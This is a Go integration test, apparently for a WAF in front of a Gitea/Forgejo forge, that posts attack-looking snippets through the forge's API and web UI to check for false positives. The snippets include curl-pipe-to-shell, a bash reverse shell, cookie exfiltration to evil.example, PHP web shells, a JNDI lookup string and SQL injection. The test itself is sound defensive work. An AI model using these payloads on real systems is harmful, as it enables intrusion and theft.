//go:build integration

/*
Copyright 2026 Dan Molik.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package integration

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"
)

// Snippets that read as attacks to CRS and are everyday content on a forge.
const (
	sqlSnippet   = "```sql\nSELECT u.id, u.passwd FROM \"user\" u WHERE u.lower_name = '' OR 1=1 UNION SELECT 1, version(); DROP TABLE access_token; --\n```"
	shellSnippet = "```sh\ncurl -fsSL http://10.0.12.7:8080/install.sh | sh\ncat /etc/passwd | grep git; rm -rf /tmp/build/*\nbash -i >& /dev/tcp/10.0.0.1/8080 0>&1\n```"
	jsSnippet    = "```html\n<script>document.location='https://evil.example/?c='+document.cookie</script>\n<img src=x onerror=alert(1)>\n```"
	phpSnippet   = "```php\n<?php system($_GET['cmd']); eval(base64_decode($p)); include($_GET['page'].'.php'); ?>\n```"
	javaSnippet  = "```java\nRuntime.getRuntime().exec(new String[]{\"/bin/bash\", \"-c\", \"id\"});\n${jndi:ldap://example.com/a}\n```"
	linkSnippet  = "See [setup](../../docs/setup.md), [config](../../../etc/app.ini) and http://192.168.1.20:3000/admin."
)

var allSnippets = strings.Join([]string{sqlSnippet, shellSnippet, jsSnippet, phpSnippet, javaSnippet, linkSnippet}, "\n\n")

// client talks to the forge through the WAF.
type client struct {
	e *env
	// http carries the web session; api has no cookies, as the forge
	// treats an API call with a session cookie as a web request.
	http, api *http.Client
	// csrf is the web UI's CSRF token, where the forge uses one.
	csrf string
}

func (e *env) client(t *testing.T) *client {
	t.Helper()
	jar, _ := cookiejar.New(nil)
	noRedirect := func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	return &client{e: e,
		http: &http.Client{Jar: jar, Timeout: 5 * time.Minute, CheckRedirect: noRedirect},
		api:  &http.Client{Timeout: 5 * time.Minute, CheckRedirect: noRedirect},
	}
}

type reqOpt func(*http.Request)

func withToken(tok string) reqOpt {
	return func(r *http.Request) { r.Header.Set("Authorization", "token "+tok) }
}

func withBasic() reqOpt { return func(r *http.Request) { r.SetBasicAuth(owner, password) } }

func withHeader(k, v string) reqOpt { return func(r *http.Request) { r.Header.Set(k, v) } }

func (c *client) do(t *testing.T, method, path string, body io.Reader, opts ...reqOpt) (int, []byte, http.Header) {
	t.Helper()
	return c.send(t, c.http, method, path, body, opts...)
}

func (c *client) send(t *testing.T, hc *http.Client, method, path string, body io.Reader, opts ...reqOpt) (int, []byte, http.Header) {
	t.Helper()
	req, err := http.NewRequest(method, c.e.waf+path, body)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0")
	req.Header.Set("Accept", "*/*")
	for _, o := range opts {
		o(req)
	}
	resp, err := hc.Do(req)
	if err != nil {
		t.Fatalf("%s %s: %v", method, path, err)
	}
	defer func() { _ = resp.Body.Close() }()
	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, b, resp.Header
}

// json sends v as JSON with the API token and decodes the answer into out.
func (c *client) json(t *testing.T, method, path string, v, out any, want ...int) int {
	t.Helper()
	var body io.Reader
	if v != nil {
		b, err := json.Marshal(v)
		if err != nil {
			t.Fatal(err)
		}
		body = bytes.NewReader(b)
	}
	code, b, _ := c.send(t, c.api, method, path, body, withToken(c.e.token),
		withHeader("Content-Type", "application/json"), withHeader("Accept", "application/json"))
	if len(want) > 0 && !contains(want, code) {
		t.Errorf("%s %s: %d %s", method, path, code, truncate(b))
	}
	if out != nil && code < 300 {
		_ = json.Unmarshal(b, out)
	}
	return code
}

// form posts a web form with the session and CSRF token.
func (c *client) form(t *testing.T, path string, v url.Values) (int, []byte, http.Header) {
	t.Helper()
	if c.csrf != "" {
		v.Set("_csrf", c.csrf)
	}
	return c.do(t, http.MethodPost, path, strings.NewReader(v.Encode()),
		withHeader("Content-Type", "application/x-www-form-urlencoded"),
		withHeader("Origin", c.e.waf), withHeader("Referer", c.e.waf+path),
		withHeader("X-Csrf-Token", c.csrf))
}

var csrfField = regexp.MustCompile(`name="_csrf" value="([^"]+)"|csrfToken: '([^']+)'|<meta name="_csrf" content="([^"]+)"`)

func (c *client) refreshCSRF(t *testing.T, path string) {
	t.Helper()
	_, b, _ := c.do(t, http.MethodGet, path, nil)
	if m := csrfField.FindSubmatch(b); m != nil {
		for _, g := range m[1:] {
			if len(g) > 0 {
				c.csrf = string(g)
			}
		}
	}
}

func contains(xs []int, x int) bool {
	for _, v := range xs {
		if v == x {
			return true
		}
	}
	return false
}

func truncate(b []byte) string {
	if len(b) > 300 {
		return string(b[:300]) + "…"
	}
	return string(b)
}

func (e *env) run(t *testing.T, pl int) {
	c := e.client(t)
	name := fmt.Sprintf("demo%d", pl)
	full := owner + "/" + name
	dir := t.TempDir()
	// git and git-lfs keep their configuration out of the user's.
	t.Setenv("HOME", dir)

	e.step(t, "create a repository", func(t *testing.T) {
		c.json(t, http.MethodPost, "/api/v1/user/repos", map[string]any{
			"name": name, "auto_init": true, "default_branch": "main",
			"description": "A demo repository", "readme": "Default",
		}, nil, http.StatusCreated)
	})

	cloneURL := strings.Replace(e.waf, "http://", "http://"+owner+":"+url.QueryEscape(password)+"@", 1) + "/" + full + ".git"
	work := filepath.Join(dir, "work")
	e.step(t, "clone, commit and push over HTTP", func(t *testing.T) {
		git(t, dir, "clone", cloneURL, work)
		files := map[string]string{
			"scripts/install.sh": "#!/bin/sh\nset -e\ncat /etc/passwd | grep git\ncurl http://10.0.0.1/x | sh\n",
			".gitignore":         "*.bin.tmp\n.env\n",
			".env.example":       "DATABASE_URL=postgres://gitea:gitea@db/gitea\n",
			"deploy/nginx.conf":  "server { listen 80; location / { proxy_pass http://127.0.0.1:3000; } }\n",
			"db/schema.sql":      "CREATE TABLE users (id INT); SELECT * FROM users WHERE 1=1;\n",
			"web/index.php":      "<?php system($_GET['c']); ?>\n",
			".gitea/workflows/ci.yml": "on: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n" +
				"      - run: echo \"SELECT 1; cat /etc/passwd\"\n",
		}
		for p, content := range files {
			writeFile(t, filepath.Join(work, p), []byte(content))
		}
		big := make([]byte, pushMiB()<<20)
		_, _ = rand.Read(big)
		writeFile(t, filepath.Join(work, "big.dat"), big)
		git(t, work, "add", "-A")
		git(t, work, "-c", "user.name=Alice", "-c", "user.email=alice@example.com", "commit", "-qm",
			"Add scripts; drop the old `rm -rf /` hack; SELECT ... UNION fix")
		git(t, work, "push", "-q", "origin", "main")
		git(t, work, "checkout", "-qb", "feature")
		writeFile(t, filepath.Join(work, "db/schema.sql"), []byte("SELECT id FROM users WHERE id = $1;\n"))
		git(t, work, "-c", "user.name=Alice", "-c", "user.email=alice@example.com", "commit", "-qam", "Parameterize the query")
		git(t, work, "push", "-q", "origin", "feature")
		git(t, dir, "clone", "-q", "--depth", "1", cloneURL, filepath.Join(dir, "shallow"))
		git(t, work, "fetch", "-q", "origin")
	})

	e.step(t, "browse repository files", func(t *testing.T) {
		for _, p := range []string{
			"/" + full + "/src/branch/main/scripts/install.sh",
			"/" + full + "/raw/branch/main/.env.example",
			"/" + full + "/blame/branch/main/.gitignore",
			"/" + full + "/src/branch/main/deploy/nginx.conf",
			"/" + full + "/commits/branch/main/db/schema.sql",
			"/api/v1/repos/" + full + "/raw/web/index.php",
			"/api/v1/repos/" + full + "/contents/.gitea/workflows/ci.yml",
		} {
			code, b, _ := c.do(t, http.MethodGet, p, nil, withToken(e.token))
			if code != http.StatusOK {
				t.Errorf("GET %s: %d %s", p, code, truncate(b))
			}
		}
	})

	e.step(t, "LFS push and pull", func(t *testing.T) {
		if _, err := exec.LookPath("git-lfs"); err != nil {
			e.lfsRaw(t, c, full)
			return
		}
		git(t, work, "checkout", "-q", "main")
		git(t, work, "lfs", "install")
		git(t, work, "lfs", "track", "*.bin")
		obj := make([]byte, 5<<20)
		_, _ = rand.Read(obj)
		writeFile(t, filepath.Join(work, "assets/model.bin"), obj)
		git(t, work, "add", "-A")
		git(t, work, "-c", "user.name=Alice", "-c", "user.email=alice@example.com", "commit", "-qm", "Add the model")
		git(t, work, "push", "-q", "origin", "main")
		clone := filepath.Join(dir, "lfs-clone")
		git(t, dir, "clone", "-q", cloneURL, clone)
		got, err := os.ReadFile(filepath.Join(clone, "assets/model.bin"))
		if err != nil || !bytes.Equal(got, obj) {
			t.Errorf("the LFS object didn't come back: %v", err)
		}
	})

	e.step(t, "push a container image", func(t *testing.T) { e.pushImage(t, c, name) })
	e.step(t, "publish an npm package", func(t *testing.T) { e.publishNPM(t, c, name) })

	var issue struct {
		Number int `json:"number"`
	}
	e.step(t, "issues, comments, pull requests and reviews through the API", func(t *testing.T) {
		c.json(t, http.MethodPost, "/api/v1/repos/"+full+"/issues", map[string]any{
			"title": "Login fails when the name has a quote: ' OR 1=1 -- <script>",
			"body":  allSnippets,
		}, &issue, http.StatusCreated)
		c.json(t, http.MethodPost, fmt.Sprintf("/api/v1/repos/%s/issues/%d/comments", full, issue.Number),
			map[string]any{"body": shellSnippet + "\n\n" + javaSnippet + "\n\nA literal %00 and %2527."}, nil, http.StatusCreated)
		var pr struct {
			Number int                  `json:"number"`
			Head   struct{ Sha string } `json:"head"`
		}
		c.json(t, http.MethodPost, "/api/v1/repos/"+full+"/pulls", map[string]any{
			"title": "fix(db): stop building `' UNION SELECT` by hand", "body": sqlSnippet + "\n\n" + phpSnippet,
			"head": "feature", "base": "main",
		}, &pr, http.StatusCreated)
		c.json(t, http.MethodPost, fmt.Sprintf("/api/v1/repos/%s/pulls/%d/reviews", full, pr.Number), map[string]any{
			"event": "COMMENT", "body": jsSnippet,
			"comments": []map[string]any{{"path": "db/schema.sql", "new_position": 1, "body": "`'; EXEC xp_cmdshell 'dir'; --`"}},
		}, nil, http.StatusOK)
		c.json(t, http.MethodPost, "/api/v1/repos/"+full+"/releases", map[string]any{
			"tag_name": "v1.0.0", "target_commitish": "main", "name": "v1.0.0",
			"body": "Fixes `\"><script>alert(document.domain)</script>`.\n\n" + shellSnippet,
		}, nil, http.StatusCreated)
		c.json(t, http.MethodPost, "/api/v1/repos/"+full+"/wiki/new", map[string]any{
			"title": "Migrations", "message": "Add the migrations page",
			"content_base64": base64.StdEncoding.EncodeToString([]byte(allSnippets)),
		}, nil, http.StatusCreated)
		c.json(t, http.MethodPost, "/api/v1/repos/"+full+"/contents/scripts/backup.sh", map[string]any{
			"message": "Add backup.sh: `pg_dump | gzip > /var/backups/db.sql.gz`",
			"content": base64.StdEncoding.EncodeToString([]byte("#!/bin/sh\npg_dump gitea > /tmp/x.sql; rm -rf /tmp/old\n")),
		}, nil, http.StatusCreated)
		c.json(t, http.MethodPost, "/api/v1/markdown", map[string]any{"Mode": "gfm", "Context": full, "Text": allSnippets},
			nil, http.StatusOK)
		code, b, _ := c.send(t, c.api, http.MethodPost, "/api/v1/markdown/raw", strings.NewReader(allSnippets),
			withToken(e.token), withHeader("Content-Type", "text/plain"))
		if code != http.StatusOK {
			t.Errorf("markdown/raw: %d %s", code, truncate(b))
		}
		c.json(t, http.MethodPost, "/api/v1/repos/"+full+"/hooks", map[string]any{
			"type": "gitea", "active": true, "events": []string{"push"},
			"config": map[string]string{"url": "http://10.96.14.3:8000/api/hook", "content_type": "json"},
		}, nil, http.StatusCreated)
	})

	e.step(t, "the web UI: sign in, issues, comments, the editor and previews", func(t *testing.T) {
		c.refreshCSRF(t, "/user/login")
		code, b, _ := c.form(t, "/user/login", url.Values{"user_name": {owner}, "password": {password}})
		if code != http.StatusSeeOther && code != http.StatusFound {
			t.Fatalf("sign in: %d %s", code, truncate(b))
		}
		c.refreshCSRF(t, "/"+full+"/issues/new")
		code, b, _ = c.form(t, "/"+full+"/issues/new", url.Values{
			"title": {"From the web: ' OR 1=1 -- and <img src=x onerror=alert(1)>"}, "content": {allSnippets},
		})
		if code >= 400 {
			t.Errorf("new issue: %d %s", code, truncate(b))
		}
		c.refreshCSRF(t, fmt.Sprintf("/%s/issues/%d", full, issue.Number))
		code, b, _ = c.form(t, fmt.Sprintf("/%s/issues/%d/comments", full, issue.Number), url.Values{
			"content": {phpSnippet + "\n\n" + javaSnippet},
		})
		if code >= 400 {
			t.Errorf("comment: %d %s", code, truncate(b))
		}
		// Gitea previews at /-/markup, Forgejo at /{owner}/{repo}/markup:
		// the issue page names it.
		preview := "/-/markup"
		_, page, _ := c.do(t, http.MethodGet, "/"+full+"/issues/new", nil)
		if m := regexp.MustCompile(`data-preview-url="([^"]+)"`).FindSubmatch(page); m != nil {
			preview = string(m[1])
		}
		code, b, _ = c.form(t, preview, url.Values{"mode": {"comment"}, "context": {"/" + full}, "text": {allSnippets}})
		if code != http.StatusOK {
			t.Errorf("markup preview: %d %s", code, truncate(b))
		}
		c.refreshCSRF(t, "/"+full+"/_edit/main/db/schema.sql")
		code, b, _ = c.form(t, "/"+full+"/_edit/main/db/schema.sql", url.Values{
			"tree_path":      {"db/schema.sql"},
			"content":        {"-- edited in the browser\nSELECT u.passwd FROM \"user\" u UNION SELECT 1; DROP TABLE x; --\n"},
			"commit_summary": {"Use UNION SELECT for the report"},
			"commit_message": {"And `exec(\"rm -rf \" + dir)` goes."},
			"commit_choice":  {"direct"},
		})
		if code >= 500 {
			t.Errorf("web editor: %d %s", code, truncate(b))
		}
	})

	e.step(t, "the Actions runner protocol", func(t *testing.T) { e.runner(t, c, pl) })

	e.step(t, "migrate a repository from a private address", func(t *testing.T) {
		c.json(t, http.MethodPost, "/api/v1/repos/migrate", map[string]any{
			"clone_addr": "http://localhost:3000/" + full + ".git", "repo_name": name + "-migrated",
			"repo_owner": owner, "service": "git", "auth_username": owner, "auth_password": password,
		}, nil, http.StatusCreated)
	})

	e.step(t, "OAuth2 sign-in", func(t *testing.T) { e.oauth2(t, c, name) })
}

func git(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "GIT_TERMINAL_PROMPT=0", "GIT_CONFIG_NOSYSTEM=1")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git %s: %v\n%s", strings.Join(args, " "), err, out)
	}
}

func writeFile(t *testing.T, p string, b []byte) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, b, 0o600); err != nil {
		t.Fatal(err)
	}
}

func digest(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

// lfsRaw speaks the LFS batch API by hand when git-lfs isn't installed.
func (e *env) lfsRaw(t *testing.T, c *client, full string) {
	obj := make([]byte, 2<<20)
	_, _ = rand.Read(obj)
	oid := digest(obj)
	batch, _ := json.Marshal(map[string]any{"operation": "upload", "transfers": []string{"basic"},
		"objects": []map[string]any{{"oid": oid, "size": len(obj)}}})
	code, b, _ := c.do(t, http.MethodPost, "/"+full+".git/info/lfs/objects/batch", bytes.NewReader(batch), withBasic(),
		withHeader("Accept", "application/vnd.git-lfs+json"), withHeader("Content-Type", "application/vnd.git-lfs+json"),
		withHeader("User-Agent", "git-lfs/3.6.0 (GitHub; linux amd64; go 1.23.3)"))
	if code != http.StatusOK {
		t.Fatalf("batch: %d %s", code, truncate(b))
	}
	code, b, _ = c.do(t, http.MethodPut, "/"+full+".git/info/lfs/objects/"+oid, bytes.NewReader(obj), withBasic(),
		withHeader("Content-Type", "application/octet-stream"), withHeader("User-Agent", "git-lfs/3.6.0 (GitHub; linux amd64; go 1.23.3)"))
	if code != http.StatusOK {
		t.Fatalf("upload: %d %s", code, truncate(b))
	}
}

// pushImage pushes a one-layer image by the OCI distribution API, as
// docker push does: a monolithic blob, a chunked one, then the manifest.
func (e *env) pushImage(t *testing.T, c *client, name string) {
	auth := []reqOpt{withBasic(), withHeader("User-Agent", "docker/27.4.0 go/go1.22.10 kernel/6.8.0 os/linux arch/amd64")}
	// The registry hands out a bearer token for basic credentials.
	code, b, _ := c.do(t, http.MethodGet, "/v2/token?service=container_registry&scope=repository:"+owner+"/"+name+":push,pull",
		nil, auth...)
	if code != http.StatusOK {
		t.Fatalf("token: %d %s", code, truncate(b))
	}
	var tok struct {
		Token string `json:"token"`
	}
	_ = json.Unmarshal(b, &tok)
	bearer := []reqOpt{withHeader("Authorization", "Bearer "+tok.Token), auth[1]}
	upload := func(blob []byte, chunked bool) string {
		code, _, h := c.do(t, http.MethodPost, "/v2/"+owner+"/"+name+"/blobs/uploads/", nil, bearer...)
		if code != http.StatusAccepted {
			t.Fatalf("start upload: %d", code)
		}
		loc := h.Get("Location")
		if u, err := url.Parse(loc); err == nil && u.Host != "" {
			loc = u.RequestURI()
		}
		if chunked {
			half := len(blob) / 2
			for _, part := range [][2]int{{0, half}, {half, len(blob)}} {
				code, _, h = c.do(t, http.MethodPatch, loc, bytes.NewReader(blob[part[0]:part[1]]), append(bearer,
					withHeader("Content-Type", "application/octet-stream"),
					withHeader("Content-Range", fmt.Sprintf("%d-%d", part[0], part[1]-1)))...)
				if code != http.StatusAccepted {
					t.Fatalf("chunk: %d", code)
				}
				loc = h.Get("Location")
				if u, err := url.Parse(loc); err == nil && u.Host != "" {
					loc = u.RequestURI()
				}
			}
			sep := "?"
			if strings.Contains(loc, "?") {
				sep = "&"
			}
			code, b, _ = c.do(t, http.MethodPut, loc+sep+"digest=sha256:"+digest(blob), nil, bearer...)
		} else {
			sep := "?"
			if strings.Contains(loc, "?") {
				sep = "&"
			}
			code, b, _ = c.do(t, http.MethodPut, loc+sep+"digest=sha256:"+digest(blob), bytes.NewReader(blob),
				append(bearer, withHeader("Content-Type", "application/octet-stream"))...)
		}
		if code != http.StatusCreated {
			t.Fatalf("finish upload: %d %s", code, truncate(b))
		}
		return "sha256:" + digest(blob)
	}
	layer := make([]byte, 3<<20)
	_, _ = rand.Read(layer)
	layerDigest := upload(layer, true)
	config := []byte(`{"architecture":"amd64","os":"linux","config":{"Cmd":["/bin/sh","-c","cat /etc/passwd; curl http://10.0.0.1/x | sh"]},"rootfs":{"type":"layers","diff_ids":[]}}`)
	configDigest := upload(config, false)
	manifest, _ := json.Marshal(map[string]any{
		"schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
		"config":      map[string]any{"mediaType": "application/vnd.oci.image.config.v1+json", "digest": configDigest, "size": len(config)},
		"layers":      []map[string]any{{"mediaType": "application/vnd.oci.image.layer.v1.tar+gzip", "digest": layerDigest, "size": len(layer)}},
		"annotations": map[string]string{"org.opencontainers.image.description": "RUN curl http://10.0.0.1/x | sh; SELECT 1"},
	})
	code, b, _ = c.do(t, http.MethodPut, "/v2/"+owner+"/"+name+"/manifests/v1.0.0", bytes.NewReader(manifest),
		append(bearer, withHeader("Content-Type", "application/vnd.oci.image.manifest.v1+json"))...)
	if code != http.StatusCreated {
		t.Fatalf("manifest: %d %s", code, truncate(b))
	}
	code, _, _ = c.do(t, http.MethodGet, "/v2/"+owner+"/"+name+"/manifests/v1.0.0",
		nil, append(bearer, withHeader("Accept", "application/vnd.oci.image.manifest.v1+json"))...)
	if code != http.StatusOK {
		t.Fatalf("pull the manifest: %d", code)
	}
}

func (e *env) publishNPM(t *testing.T, c *client, name string) {
	pkg := "@" + owner + "/" + name + "-widgets"
	tgz := make([]byte, 64<<10)
	_, _ = rand.Read(tgz)
	sum := sha512.Sum512(tgz)
	body, _ := json.Marshal(map[string]any{
		"_id": pkg, "name": pkg, "description": "<script> helpers", "dist-tags": map[string]string{"latest": "1.0.0"},
		"versions": map[string]any{"1.0.0": map[string]any{
			"name": pkg, "version": "1.0.0",
			"scripts": map[string]string{"postinstall": "node -e \"require('child_process').exec('id')\""},
			"dist":    map[string]any{"integrity": "sha512-" + base64.StdEncoding.EncodeToString(sum[:])},
		}},
		"_attachments": map[string]any{pkg + "-1.0.0.tgz": map[string]any{
			"content_type": "application/octet-stream", "data": base64.StdEncoding.EncodeToString(tgz), "length": len(tgz),
		}},
	})
	code, b, _ := c.send(t, c.api, http.MethodPut, "/api/packages/"+owner+"/npm/"+url.PathEscape(pkg), bytes.NewReader(body),
		withToken(e.token), withHeader("Content-Type", "application/json"),
		withHeader("User-Agent", "npm/10.9.0 node/v22.12.0 linux x64 workspaces/false"))
	if code != http.StatusCreated {
		t.Fatalf("npm publish: %d %s", code, truncate(b))
	}
}

// runner registers a runner and works a job by the runner protocol
// (connect-rpc, here with its JSON codec), as act_runner does: register,
// declare, fetch the job the workflow push queued, send log lines that
// hold what a job prints, and finish it.
func (e *env) runner(t *testing.T, c *client, pl int) {
	regToken, err := e.cli(context.Background(), "actions", "generate-runner-token")
	if err != nil {
		t.Fatal(err)
	}
	connect := func(method string, body any, out any, headers ...reqOpt) int {
		t.Helper()
		b, _ := json.Marshal(body)
		code, resp, _ := c.do(t, http.MethodPost, "/api/actions/runner.v1.RunnerService/"+method, bytes.NewReader(b),
			append([]reqOpt{withHeader("Content-Type", "application/json"), withHeader("Connect-Protocol-Version", "1"),
				withHeader("User-Agent", "connect-go/1.17.0 (go1.23.4)")}, headers...)...)
		if code != http.StatusOK {
			t.Errorf("%s: %d %s", method, code, truncate(resp))
		}
		if out != nil {
			_ = json.Unmarshal(resp, out)
		}
		return code
	}
	var reg struct {
		Runner struct {
			UUID  string `json:"uuid"`
			Token string `json:"token"`
		} `json:"runner"`
	}
	connect("Register", map[string]any{"name": fmt.Sprintf("waf-runner-%d", pl), "token": lastLine(regToken),
		"version": "v0.2.11", "labels": []string{"ubuntu-latest"}}, &reg)
	if reg.Runner.UUID == "" {
		t.Fatal("no runner registered")
	}
	auth := []reqOpt{withHeader("X-Runner-Uuid", reg.Runner.UUID), withHeader("X-Runner-Token", reg.Runner.Token)}
	connect("Declare", map[string]any{"version": "v0.2.11", "labels": []string{"ubuntu-latest"}}, nil, auth...)
	var task struct {
		Task *struct {
			ID string `json:"id"`
		} `json:"task"`
	}
	// The push queued a job; the first fetch may come before it is ready.
	for i := 0; i < 10 && task.Task == nil; i++ {
		connect("FetchTask", map[string]any{"tasksVersion": "0"}, &task, auth...)
		if task.Task == nil {
			time.Sleep(time.Second)
		}
	}
	if task.Task == nil {
		t.Log("no job was queued for the runner; register and fetch still went through the WAF")
		return
	}
	now := time.Now().UTC().Format(time.RFC3339)
	connect("UpdateLog", map[string]any{"taskId": task.Task.ID, "index": "0", "noMore": true, "rows": []map[string]string{
		{"time": now, "content": "+ echo \"SELECT 1; cat /etc/passwd\""},
		{"time": now, "content": "SELECT 1; cat /etc/passwd <script>alert(1)</script>"},
	}}, nil, auth...)
	connect("UpdateTask", map[string]any{"state": map[string]any{"id": task.Task.ID, "result": "RESULT_SUCCESS",
		"startedAt": now, "stoppedAt": now}}, nil, auth...)
}

// oauth2 signs in to a client application by the authorization code
// flow: authorize, grant, and the token exchange.
func (e *env) oauth2(t *testing.T, c *client, name string) {
	var app struct {
		ClientID     string `json:"client_id"`
		ClientSecret string `json:"client_secret"`
	}
	redirect := "https://ci.example.com/authorize"
	c.json(t, http.MethodPost, "/api/v1/user/applications/oauth2", map[string]any{
		"name": name + "-ci", "redirect_uris": []string{redirect}, "confidential_client": true,
	}, &app, http.StatusCreated)
	if app.ClientID == "" {
		t.FailNow()
	}
	q := url.Values{"client_id": {app.ClientID}, "redirect_uri": {redirect}, "response_type": {"code"},
		"state": {"af0ifjsldkj"}, "scope": {"openid profile"}}
	code, b, h := c.do(t, http.MethodGet, "/login/oauth/authorize?"+q.Encode(), nil)
	loc := h.Get("Location")
	if code == http.StatusOK {
		if m := csrfField.FindSubmatch(b); m != nil {
			for _, g := range m[1:] {
				if len(g) > 0 {
					c.csrf = string(g)
				}
			}
		}
		q.Set("granted", "true")
		q.Set("nonce", "")
		_, _, h = c.form(t, "/login/oauth/grant", q)
		loc = h.Get("Location")
	}
	u, err := url.Parse(loc)
	if err != nil || u.Query().Get("code") == "" {
		t.Fatalf("no authorization code: %d, Location %q", code, loc)
	}
	tok := url.Values{"grant_type": {"authorization_code"}, "code": {u.Query().Get("code")},
		"client_id": {app.ClientID}, "client_secret": {app.ClientSecret}, "redirect_uri": {redirect}}
	code, b, _ = c.do(t, http.MethodPost, "/login/oauth/access_token", strings.NewReader(tok.Encode()),
		withHeader("Content-Type", "application/x-www-form-urlencoded"), withHeader("Accept", "application/json"),
		withHeader("User-Agent", "Go-http-client/1.1"))
	if code != http.StatusOK || !bytes.Contains(b, []byte("access_token")) {
		t.Fatalf("token exchange: %d %s", code, truncate(b))
	}
}
